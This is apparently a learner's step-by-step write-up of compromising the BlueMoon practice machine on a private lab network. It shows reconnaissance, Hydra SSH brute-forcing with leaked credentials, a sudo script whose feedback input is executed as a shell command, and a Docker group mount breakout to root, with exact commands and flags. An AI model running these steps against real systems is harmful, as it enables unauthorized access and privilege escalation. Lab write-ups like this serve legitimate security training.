# BlueMoon – Vulnerable Machine Walkthrough

This is my write-up for **BlueMoon**. I did this on my own Kali VM, with the target machine running in the same local network (`192.168.229.0/24`). The goal of the box is to get the user flag, then get the root flag.

I'm writing this mainly for myself, so I can look back at it later, but also so I remember *why* I ran each command.

## Machine info

- Target OS: Debian 10 (BlueMoon 4.19.0-14-amd64)
- Target IP (in my lab): `192.168.229.133`
- Open ports: 21 (ftp), 22 (ssh), 80 (http)

## Tools I used

`ifconfig`, `nmap`, `gobuster`, a browser, `zxing.org` (online QR decoder), `ftp`, `hydra`, `ssh`, `sudo`, `python3`, `docker`

## Methodology

I followed the normal pentest flow instead of jumping straight to exploits:

1. **Reconnaissance** — find my own IP, find the target on the network.
2. **Scanning & Enumeration** — full port scan, check the website, brute-force hidden directories, decode whatever I find.
3. **Initial Foothold** — use the creds/info from enumeration to actually log into something and get a shell → **User flag #1**.
4. **Privilege Escalation (horizontal)** — look for `sudo` rights or misconfigured scripts to move to another user → **User flag #2**.
5. **Privilege Escalation (vertical, to root)** — look at that user's group membership/permissions to go all the way to root → **Root flag**.

Each phase below shows the exact command, why I ran it, what it found, and a screenshot of the result right under it which not pushed to the end.

---

## Phase 1 — Reconnaissance

First step in any pentest: figure out what's alive on the network and what's exposed.

### 1. Finding my own IP

First thing I did was check my own machine's IP, so I know which subnet to scan.

```bash
ifconfig
```

My Kali box was on `192.168.229.129/24`, so the target should be somewhere in that same `/24` range.

![ifconfig](images/01-ifconfig.png)

### 2. Finding the target on the network

```bash
nmap -sn 192.168.229.0/24
```

`-sn` means "no port scan, just check which hosts are alive" (ping scan). This just pings every IP in that range and tells me which ones answer. One of the hosts that showed up was `192.168.229.133`, which turned out to be the target.

![host discovery](images/02-nmap-host-discovery.png)

### 3. Scanning all ports on the target

```bash
nmap -sV -p- 192.168.229.133
```

- `-p-` scans **all 65535 ports**, not just the common 1000. I did this because sometimes services hide on weird ports.
- `-sV` tries to grab the version of whatever is running on each open port.

Result: port 21 (ftp), 22 (ssh) and 80 (http) are open.

![full port scan](images/03-nmap-full-port-scan.png)

## Phase 2 — Scanning & Enumeration

Now that I know what ports are open, I need to dig into each service and see what's actually reachable/usable.

### 4. Checking the website

I opened `http://192.168.229.133` in the browser. It's just a welcome page, "Are You Ready To Play With Me", nothing useful on the page itself, no real content to work with.

![website homepage](images/04-website-homepage.png)

### 5. Looking for hidden folders/files

Since the website didn't show anything useful, the next move is to brute-force directories, in case there's a page that isn't linked anywhere.

```bash
gobuster dir -u http://192.168.229.133 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

- `dir` tells gobuster to brute-force directories/files.
- `-u` is the target URL.
- `-w` is the wordlist gobuster will try one by one.

It found `hidden_text` (status 200), so there's a page the web server has but doesn't link to anywhere.

![gobuster result](images/05-gobuster-result.png)

### 6. Checking the hidden page

Going to `/hidden_text` just shows a "Maintenance" message with a "Thank you" link.

![hidden_text page](images/06-hidden-text-page.png)

Clicking "Thank you" takes me to another page, and on that page there's a QR code image (`.QR_C0d3.png`).

![QR code page](images/07-qr-code-page.png)

### 7. Decoding the QR code

I downloaded the QR image and uploaded it to [zxing.org/w/decode](https://zxing.org/w/decode.jspx), which is a free online QR decoder.

The QR code wasn't just a plain username/password — it was actually a whole little FTP login script:

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

So basically: username `userftp`, password `ftpp@ssword`.

![QR decoded](images/08-qr-code-decoded.png)

## Phase 3 — Initial Foothold (Gaining Access)

Time to use what enumeration gave me (the FTP creds from the QR code) to actually get into something, and work toward a real login.

### 8. Logging into FTP

```bash
ftp 192.168.229.133
```

Logged in using the credentials from the QR code.

![ftp login](images/09-ftp-login.png)

```bash
ls
```

Checked what files are sitting in the FTP folder. Found `information.txt` and `p_lists.txt`.

![ftp ls](images/10-ftp-ls.png)

### 9. Grabbing the files

```bash
get information.txt
get p_lists.txt
```

`get` just downloads a file from the FTP server to my own machine, so I can read it locally.

![ftp get files](images/11-ftp-get-files.png)

### 10. Reading information.txt

```bash
cat information.txt
```

This file is basically a hint note: it says "Hello robin", and tells me there's a password list I can use to find the real password, since the user "robin" picked a weak one.

So now I have a username: **robin**.

![information.txt](images/12-cat-information-txt.png)

### 11. Reading p_lists.txt

```bash
cat p_lists.txt
```

This is a custom password wordlist (not rockyou.txt, a small list made specifically for this box). I'll use this with robin's username to try to brute-force SSH.

![p_lists.txt](images/13-cat-p-lists-txt.png)

### 12. Cracking SSH login with Hydra

```bash
hydra -l robin -P p_lists.txt ssh://192.168.229.133
```

- `-l robin` → try this one username
- `-P p_lists.txt` → try every password in this file
- `ssh://...` → target the SSH service

Hydra found a working combo:

**Login:** robin
**Password:** k4rv3ndh4nh4ck3r

![hydra result](images/14-hydra-cracked-ssh.png)

### 13. Logging in as robin

```bash
ssh robin@192.168.229.133
```

Logged in using the cracked credentials.

![ssh login](images/15-ssh-login-robin.png)

### 14. Looking around robin's home folder

```bash
ls -al
```

`-a` shows hidden files too (the ones starting with a dot), `-l` shows it in a detailed list (permissions, owner, size, etc). There's a `project` folder and a `user1.txt` file here.

![ls -al](images/16-ls-al-home-robin.png)

```bash
cat user1.txt
```

**User flag #1:**
```
Fl4g{u5er1r34ch3d5ucc355fully}
```

![user1 flag](images/17-user1-flag.png)

## Phase 4 — Privilege Escalation (robin → jerry)

Got a low-privilege shell as robin. Now I need to look for a way to move to another account.

### 15. Checking for privilege escalation paths

```bash
sudo -l
```

This shows which commands I (as robin) am allowed to run with `sudo`. It turns out robin can run one specific script **as the user jerry**, with no password needed:

```
(jerry) NOPASSWD: /home/robin/project/feedback.sh
```

So the plan now is: use this script to become jerry.

![sudo -l](images/18-sudo-l.png)

### 16. Reading the script before running it

Never run something blind if I can read it first.

```bash
cd project
cat feedback.sh
```

The script asks for a name and a "feedback" message, then it does this:

```bash
#!/bin/bash
read -p "Enter Your Name : " name
read -p "Enter You FeedBack About This Target Machine : " feedback
$feedback 2>/dev/null
```

And there's the bug: whatever I type as "feedback" gets **executed as a shell command** (`$feedback` is run directly, with no checking at all). So if I type `/bin/bash` as my feedback, the script will try to run `/bin/bash` — and since the whole script runs as jerry (because of the sudo rule), I get a shell as jerry.

![feedback.sh content](images/19-cat-feedback-sh.png)

### 17. Running the script as jerry

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

![running feedback.sh](images/20-run-feedback-as-jerry.png)

When it asked for my name, I typed anything. When it asked for feedback, I typed `/bin/bash`. That dropped me into a shell running as jerry. From there I just poked around:

```bash
whoami
pwd
cd /home/jerry
ls
cat user2.txt
```

**User flag #2:**
```
Fl4g{Y0ur34ch3du53r25uc355ful1y}
```

![user2 flag](images/21-feedback-exploit-user2-flag.png)

### 18. Getting a proper shell

The shell I got from the script is a bit limited (no tab-completion, ctrl+c kills it, etc), so I upgraded it to a real TTY shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This spawns `/bin/bash` through Python's `pty` module, which gives a proper interactive terminal instead of the raw pipe I had before.

![pty shell](images/22-pty-shell-jerry.png)

## Phase 5 — Privilege Escalation (jerry → root)

Got a shell as jerry. Last step: find a way from here to full root access.

### 19. Checking jerry's groups

```bash
id
```

jerry is in the `docker` group:

```
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Being in the `docker` group is basically root-equivalent on most boxes, because Docker runs as root under the hood, and anyone who can talk to the Docker daemon can mount the host filesystem.

![id output](images/23-id-docker-group.png)

### 20. Checking available docker images

```bash
docker image ls
```

There's an `alpine` image already pulled, so I don't even need internet access to pull one myself.

![docker image ls](images/24-docker-image-ls.png)

### 21. Breaking out to root using docker

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

What this does:
- `-v /:/mnt` mounts the **host's entire root filesystem** into the container at `/mnt`.
- `chroot /mnt sh` makes the container treat that mounted folder as its own `/`, and drops me into a shell there.

Since the Docker daemon runs as root, the shell I land in is root — but it's actually root on the real host machine, not just inside the container.

```bash
id
```
```
uid=0(root) gid=0(root) groups=0(root),...,27(sudo)
```

![docker breakout](images/25-docker-breakout-root.png)

### 22. Confirming I'm really on the host

```bash
cd /home
ls
```

Shows `jerry`, `robin`, `userftp` — the real users on the box, so yes, this is the actual host filesystem, not just the alpine container.

![home folder](images/26-root-ls-home.png)

### 23. Getting the root flag

```bash
cd /root
ls -al
cat root.txt
```

![root folder listing](images/27-root-ls-al-root.png)

**Root flag:**
```
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
```

![root flag](images/28-root-flag.png)

> ✅ **Root access obtained.** Full compromise confirmed with `id` showing `uid=0(root)` and `root.txt` read directly from `/root`.

---

## Summary of flags

| Flag | Value |
|---|---|
| User 1 | `Fl4g{u5er1r34ch3d5ucc355fully}` |
| User 2 | `Fl4g{Y0ur34ch3du53r25uc355ful1y}` |
| Root | `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}` |

## Attack path, short version

```
nmap scan → hidden directory (gobuster) → QR code → FTP creds
   → wordlist + hydra → crack robin's SSH password → user1.txt
   → sudo -l → feedback.sh has command injection → jerry → user2.txt
   → jerry in docker group → docker mount host root → root.txt
```

## What I learned from this box

A few things stuck with me after doing this one:

- Hiding a page from the website's navigation doesn't actually protect it — `hidden_text` was still reachable, gobuster found it in seconds.
- Putting credentials inside a QR code isn't real security either, it's just obfuscation. Once it's decoded it's plain text.
- Never run a script as another user (even through `sudo`) without reading it first. The `feedback.sh` bug is a good example of how dangerous it is to run user input directly as a command.
- Being added to the `docker` group is basically the same as having root, because Docker itself runs as root. If a normal user can run docker commands, they can mount the host disk and read/write anything.

## Disclaimer

This write-up is for a deliberately vulnerable practice machine on a private lab network. It's meant for learning purposes only.
